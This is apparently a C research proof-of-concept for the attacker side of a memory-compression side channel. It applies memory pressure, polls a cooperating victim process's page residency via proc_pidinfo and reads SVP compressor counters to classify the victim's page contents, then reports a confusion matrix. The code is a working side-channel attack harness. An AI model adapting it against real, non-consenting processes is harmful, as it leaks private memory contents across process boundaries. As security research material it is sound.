/*
 * SVP side-channel attacker.
 *
 * Classifies victim pages as ZERO / SINGLE_VALUE / NORMAL by
 * tight-polling the victim page's residency via proc_pidinfo and
 * capturing SVP counter deltas at the exact moment the page gets
 * compressed.
 *
 * Protocol:
 *   0. Receive victim PID + page address.
 *   1. Send command ('z', 's', or 'n') to victim.
 *   2. Wait for ack (page is resident).
 *   3. Tight-poll: read SVP counters + check residency.
 *   4. When page leaves residency, capture SVP delta.
 *   5. Classify from delta.
 */

#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <unistd.h>
#include <libproc.h>
#include <sys/proc_info.h>

#include "wkdm.h"
#include "common.h"
#include "svp_pressure.h"
#include "svp.h"

#define SOCK_PATH "/tmp/svp_sc.sock"
#define TRIALS_PER_CLASS 50
#define EVICTION_TIMEOUT_NS (5ULL * 1000000000ULL) /* 5s */

static int connect_victim(void) {
  int fd = socket(AF_UNIX, SOCK_STREAM, 0);
  struct sockaddr_un addr = {0};
  addr.sun_family = AF_UNIX;
  strlcpy(addr.sun_path, SOCK_PATH, sizeof(addr.sun_path));

  for (int i = 0; i < 20; i++) {
    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) == 0)
      return fd;
    usleep(200000);
  }
  perror("connect");
  return -1;
}

static inline int page_resident(pid_t pid, uint64_t addr) {
  struct proc_regioninfo ri;
  int ret = proc_pidinfo(pid, PROC_PIDREGIONINFO, addr, &ri, sizeof(ri));
  if (ret <= 0)
    return -1;
  return (ri.pri_pages_resident > 0) ? 1 : 0;
}

/*
 * Tight-poll SVP counters + page residency.
 * Returns the SVP delta captured in the polling interval when the
 * page transitioned from resident to non-resident.
 * Returns 0 on success, -1 on timeout.
 */
static int poll_eviction_svp(pid_t pid, uint64_t addr,
                             uint64_t timeout_ns,
                             svp_counters_t *out_delta) {
  uint64_t deadline = now_ns() + timeout_ns;
  svp_counters_t prev, cur, final;
  svp_read(&prev);

  while (now_ns() < deadline) {
    svp_read(&cur);
    if (page_resident(pid, addr) == 0) {
      /*
       * Race fix: compression may have occurred between svp_read(&cur)
       * and page_resident(). Read once more to ensure we capture it.
       * Use prev (2 iterations back) as baseline to cover both cases.
       */
      svp_read(&final);
      svp_delta(&prev, &final, out_delta);
      return 0;
    }
    prev = cur;
  }

  return -1; /* timeout */
}

int main(void) {
  pin_perf_core(0);

  uint64_t phys = get_phys_mem();
  LOG_INFO("attacker: physical RAM %.2f GB\n",
           (double)phys / (1024.0 * 1024 * 1024));

  /* Connect to victim. */
  int conn = connect_victim();
  if (conn < 0) return 1;
  LOG_INFO("attacker: connected to victim\n");

  /* Receive victim PID and page address. */
  pid_t victim_pid;
  uint64_t victim_addr;
  if (read(conn, &victim_pid, sizeof(victim_pid)) != sizeof(victim_pid) ||
      read(conn, &victim_addr, sizeof(victim_addr)) != sizeof(victim_addr)) {
    LOG_ERROR("attacker: failed to receive victim info\n");
    return 1;
  }
  LOG_INFO("attacker: victim pid=%d page=0x%llx\n",
           victim_pid, (unsigned long long)victim_addr);

  /* Verify we can read residency. */
  int res = page_resident(victim_pid, victim_addr);
  LOG_INFO("attacker: initial residency check = %d\n", res);
  if (res < 0) {
    LOG_ERROR("attacker: cannot read victim residency (same uid?)\n");
    return 1;
  }

  /* Set up memory pressure. */
  pressure_t pressure;
  if (setup_pressure(&pressure, phys, 512, 50, 2, 10) < 0) {
    LOG_ERROR("attacker: failed to set up pressure\n");
    return 1;
  }
  LOG_INFO("attacker: pressure established, settling...\n");
  sleep(2);

  /* Run trials. */
  const char classes[] = {'z', 's', 'n'};
  const char *labels[] = {"ZERO", "SINGLE_VALUE", "NORMAL"};

  int correct[3] = {0};
  int total[3] = {0};
  int confusion[3][4] = {{0}};  /* [true_class][predicted_class] */
  int timeouts = 0;

  LOG_RESULT("trial,true_class,predicted_class,dz,dnz,correct,poll_us\n");

  int trial = 0;
  for (int cls = 0; cls < 3; cls++) {
    for (int t = 0; t < TRIALS_PER_CLASS; t++) {
      /* Tell victim which page to prepare. */
      char cmd = classes[cls];
      write(conn, &cmd, 1);

      /* Wait for ack (page is ready and resident). */
      char ack;
      if (read(conn, &ack, 1) != 1 || ack != 'r') {
        LOG_ERROR("attacker: no ack from victim\n");
        goto done;
      }

      /* Tight-poll for eviction. */
      svp_counters_t delta;
      uint64_t t0 = now_ns();
      int rc = poll_eviction_svp(victim_pid, victim_addr,
                                 EVICTION_TIMEOUT_NS, &delta);
      uint64_t poll_us = (now_ns() - t0) / 1000;

      if (rc < 0) {
        LOG_WARN("attacker: timeout waiting for eviction (trial %d)\n", trial);
        timeouts++;
        LOG_RESULT("%d,%s,TIMEOUT,0,0,0,%llu\n",
                   trial++, labels[cls], (unsigned long long)poll_us);
        total[cls]++;
        continue;
      }

      page_class_t predicted = svp_classify(&delta);
      int is_correct = (int)predicted == cls;
      correct[cls] += is_correct;
      total[cls]++;
      confusion[cls][predicted]++;

      LOG_RESULT("%d,%s,%s,%llu,%llu,%d,%llu\n",
                 trial++, labels[cls], page_class_str[predicted],
                 delta.zval_comp, delta.nzval_comp, is_correct,
                 (unsigned long long)poll_us);
    }
  }

done:
  /* Summary. */
  LOG_INFO("\n--- Confusion Matrix ---\n");
  LOG_INFO("%15s  %8s %8s %8s %8s\n", "", "pred_Z", "pred_SV", "pred_N", "pred_A");
  for (int i = 0; i < 3; i++) {
    LOG_INFO("%15s  %8d %8d %8d %8d  (acc: %.1f%%)\n",
             labels[i],
             confusion[i][0], confusion[i][1], confusion[i][2], confusion[i][3],
             total[i] ? 100.0 * correct[i] / total[i] : 0.0);
  }

  int total_correct = correct[0] + correct[1] + correct[2];
  int total_trials = total[0] + total[1] + total[2];
  LOG_INFO("\nOverall accuracy: %d/%d = %.1f%% (timeouts: %d)\n",
           total_correct, total_trials,
           total_trials ? 100.0 * total_correct / total_trials : 0.0,
           timeouts);

  /* Cleanup. */
  char quit = 'q';
  write(conn, &quit, 1);
  close(conn);
  teardown_pressure(&pressure);
  return 0;
}
